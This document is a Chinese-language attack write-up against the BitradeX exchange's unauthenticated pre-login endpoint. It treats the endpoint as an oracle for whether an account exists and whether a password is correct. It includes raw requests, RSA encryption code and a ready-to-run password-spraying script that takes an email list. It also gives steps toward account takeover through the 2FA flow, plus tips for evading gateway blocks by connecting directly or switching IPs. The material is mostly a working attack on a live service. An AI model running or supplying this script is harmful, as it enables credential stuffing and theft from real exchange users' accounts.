# BitradeX 免图形码预登录端点：账号存在性 + 密码正确性双 oracle 撞密

入口：`POST https://app.bitradex.ai/v1/uaa/authorize/loginByFaBeforeCheck`
前置：无需登录、无需 token、无需图形码；只需目标邮箱 + 服务端下发的 RSA 公钥。

## 0. 为什么这条路成立（判据）

| 返回 code | 含义 | 说明 |
|---|---|---|
| 0 | 口令正确 | `data.faResultId` + `data.faItems[]`，已进入第二因子环节 |
| 604 | 口令错误 | `msgInfo.args["0"]` = 剩余次数（4→3→2→1） |
| 902 | 账号不存在 | 账号存在性 oracle |
| 907 | 24h 锁定 | 同一账号累计 5 次试错后 |

即：该端点同时证明「账号真实存在」和「密码真实正确」，且服务端未做账号级以外的限流（批量 374 邮箱无 429 / 无 WAF / 无 IP 封禁，约 0.5s/发）。

## 1. 取公钥（匿名）

```
POST /v1/uaa/authorize/passwd/publicKey HTTP/1.1
Host: app.bitradex.ai
check_agent: app_traffic
device: app
Content-Type: application/json

{}
```

```
HTTP/1.1 200
{"code":0,"data":{"passwdId":"<id>","publicKey":"MIGfMA0GCSqGSIb3DQEBAQUAA4GN..."}}
```

`publicKey` 是 SPKI DER 的 base64；`passwdId` 可跨用户复用，一批撞密只需取一次。

## 2. 加密口令

RSA **PKCS#1 v1.5** 填充（不是 OAEP），对原始口令字节加密后 base64：

```python
import base64, textwrap
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

def b64_to_pem(b64_der: str) -> bytes:
    body = "\n".join(textwrap.wrap(b64_der, 64))
    return f"-----BEGIN PUBLIC KEY-----\n{body}\n-----END PUBLIC KEY-----".encode()

def encrypt(pwd: str, b64_der: str) -> str:
    pub = serialization.load_pem_public_key(b64_to_pem(b64_der))
    ct = pub.encrypt(pwd.encode(), padding.PKCS1v15())
    return base64.b64encode(ct).decode()
```

## 3. 单发校验

```
POST /v1/uaa/authorize/loginByFaBeforeCheck HTTP/1.1
Host: app.bitradex.ai
check_agent: app_traffic
device: app
Content-Type: application/json

{"userName":"<email>","loginPwd":"<base64(RSA_PKCS1_v1_5(pwd))>","passwdId":"<id>"}
```

成功（口令正确）：

```json
{"code":0,"msg":"Success.","data":{
  "faResultId":"8b493bcaddd641af8877795f7c53eb72",
  "faItems":[{"msgType":"USER_2001","validateItemType":0,"priority":1}],
  "email":"<email>"}}
```

失败：

```json
{"code":604,"msg":"Password error, please re-enter, you have 4 attempts remaining",
 "msgInfo":{"args":{"0":4}}}
{"code":907,"msg":"Too many incorrect password attempts, please try again after 24 hours"}
{"code":902,"msg":"<用户不存在>"}
```

## 4. 批量撞密脚本

```python
#!/usr/bin/env python3
"""BitradeX loginByFaBeforeCheck 免图形码口令校验/password spray.
用法: python bitradex_loginbyfabeforecheck_spray.py emails.txt \
        --passwords Aa123456,123456,Abc123456 --rate 0.5 --out result.jsonl
前提: 直连 app.bitradex.ai（不走代理），仅需邮箱列表。
"""
import argparse, base64, json, sys, textwrap, time, urllib.request, urllib.parse
from urllib.error import HTTPError, URLError

from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

BASE = "https://app.bitradex.ai"
HDR = {
    "check_agent": "app_traffic",
    "device": "app",
    "lang": "en",
    "client-lang": "en",
    "Content-Type": "application/json",
    "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
}

# 直连：忽略 HTTP_PROXY/HTTPS_PROXY，否则会被网关/边缘拦
_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def post(path, payload, timeout=15):
    req = urllib.request.Request(
        BASE + path,
        data=json.dumps(payload).encode(),
        headers=HDR,
        method="POST",
    )
    try:
        with _OPENER.open(req, timeout=timeout) as r:
            return json.loads(r.read().decode() or "{}")
    except HTTPError as e:
        return {"code": -e.code, "msg": e.read().decode(errors="ignore")[:200]}
    except URLError as e:
        return {"code": -1, "msg": str(e)}


def get_key():
    j = post("/v1/uaa/authorize/passwd/publicKey", {})
    d = (j or {}).get("data") or {}
    if not d.get("publicKey"):
        raise SystemExit("取公钥失败: %s" % j)
    return d["publicKey"], d["passwdId"]


def enc(pwd, b64_der):
    body = "\n".join(textwrap.wrap(b64_der, 64))
    pem = ("-----BEGIN PUBLIC KEY-----\n%s\n-----END PUBLIC KEY-----" % body).encode()
    pub = serialization.load_pem_public_key(pem)
    return base64.b64encode(pub.encrypt(pwd.encode(), padding.PKCS1v15())).decode()


def check(email, pwd, pub, pid):
    """返回 (code, 说明)。code 0=口令正确 604=错误 902=不存在 907=锁定"""
    j = post("/v1/uaa/authorize/loginByFaBeforeCheck",
             {"userName": email, "loginPwd": enc(pwd, pub), "passwdId": pid})
    c = j.get("code")
    note = ""
    if c == 0:
        d = j.get("data") or {}
        items = ",".join(str(i.get("msgType")) for i in (d.get("faItems") or []))
        note = "HIT faResultId=%s faItems=%s" % (d.get("faResultId"), items)
    elif c == 604:
        try:
            note = "wrong, remain=%s" % j["msgInfo"]["args"]["0"]
        except Exception:
            note = j.get("msg", "")
    elif c == 902:
        note = "no such user"
    elif c == 907:
        note = "locked 24h"
    else:
        note = str(j.get("msg"))[:120]
    return c, note, j


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("emails")
    ap.add_argument("--passwords", default="Aa123456,123456,Abc123456")
    ap.add_argument("--rate", type=float, default=0.5, help="每发间隔秒")
    ap.add_argument("--out", default="result.jsonl")
    a = ap.parse_args()

    emails = [l.strip() for l in open(a.emails, encoding="utf-8") if l.strip()]
    pwds = [p.strip() for p in a.passwords.split(",") if p.strip()]
    pub, pid = get_key()
    print("[*] passwdId=%s emails=%d pwds=%d" % (pid, len(emails), len(pwds)))

    n = 0
    with open(a.out, "a", encoding="utf-8") as fo:
        for em in emails:
            locked = False
            for p in pwds:            # 每账号最多 5 次，超过即 907，故候选口令 ≤5 条
                c, note, raw = check(em, p, pub, pid)
                rec = {"email": em, "pwd": p, "code": c, "note": note}
                fo.write(json.dumps(rec, ensure_ascii=False) + "\n"); fo.flush()
                n += 1
                if c == 0:
                    print("[HIT] %s  %s  %s" % (em, p, note))
                    break
                if c == 907:
                    locked = True
                    break
                if c == 902:          # 账号不存在，直接下一账号
                    break
                time.sleep(a.rate)
            if locked:
                print("[-] %s locked" % em)
    print("[*] done, %d requests -> %s" % (n, a.out))


if __name__ == "__main__":
    main()
```

## 5. 命中后的下一步（本次止步于此）

`faItems[].msgType=USER_2001` 即邮箱验证码第二因子，需先：

```
POST /v1/user/msg/doSendCode?codeType=USER_2001
```

再：

```
POST /v1/uaa/authorize/loginBy2FaNew
{"faResultId":"<上一步>","code":"<邮箱收到的6位>"}
```

本次对命中账号不带 doSendCode 直调 loginBy2FaNew → `{"code":1302,"msg":"Current operation has timed out, please restart your process"}`，说明第二因子无法跳过；命中邮箱为 qq/gmail 不可自读，故未取得 accessToken。若目标账号未绑 2FA 或邮箱可自读（如站内自有域邮箱），此步即可接管。

## 6. 失败排查

- 恒定 604 且剩余次数正常递减 → 公钥填充用了 OAEP，改 PKCS1_v1_5。
- 网关 403 / 边缘 444 → 缺 `check_agent: app_traffic`、`device: app`，或走了代理（须直连）。
- 全量 902 → `userName` 大小写/空格不一致，或 passwdId 已过期（重取公钥）。
- 撞到 907 → 该账号 24h 内已用掉额度，换账号，不要重试。
- 大批量后突然全 403/444 → 出口 IP 被边缘处置，换出口或降速。